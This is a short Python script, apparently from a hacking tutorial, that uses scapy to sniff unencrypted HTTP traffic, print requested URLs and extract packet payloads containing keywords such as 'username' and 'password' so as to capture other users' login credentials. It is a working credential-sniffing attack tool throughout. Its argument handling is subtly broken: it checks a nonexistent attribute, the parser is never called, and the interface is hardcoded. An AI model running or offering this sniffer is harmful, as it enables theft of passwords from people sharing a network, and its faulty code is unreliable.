#!/usr/bin/env python

import scapy.all as scapy
from scapy.all import Raw
from scapy.layers import http
import argparse

def get_arguments():
    parser = argparse.ArgumentParser()
    parser.add_argument("-i", "--interface", dest="interface", help="Interface to sniff on")
    arg = parser.parse_args()
    if not arg.clinterface:
        parser.error("[-] No interface specified, use --help for more information")
    else:
        return arg

def sniff(interface):
    scapy.sniff(iface = interface, store = False, prn = sniffed_packet)

def get_url(packet):
    return packet[http.HTTPRequest].Host + packet[http.HTTPRequest].Path

def get_login_info(packet):
    if packet.haslayer(scapy.Raw):
        load = str(packet[scapy.Raw].load)
        keywords = ["username", "user", "login", "password", "pass"]
        for keyword in keywords:
            if keyword in load:
                return load

def sniffed_packet(packet):
    if packet.haslayer(http.HTTPRequest):
        url = get_url(packet)
        print("[+] HTTP Request >> " + url.decode())

        login_info = get_login_info(packet)
        if login_info:
            print("\n\n[+] Login Info >> " + login_info + "\n\n")


sniff("eth0")
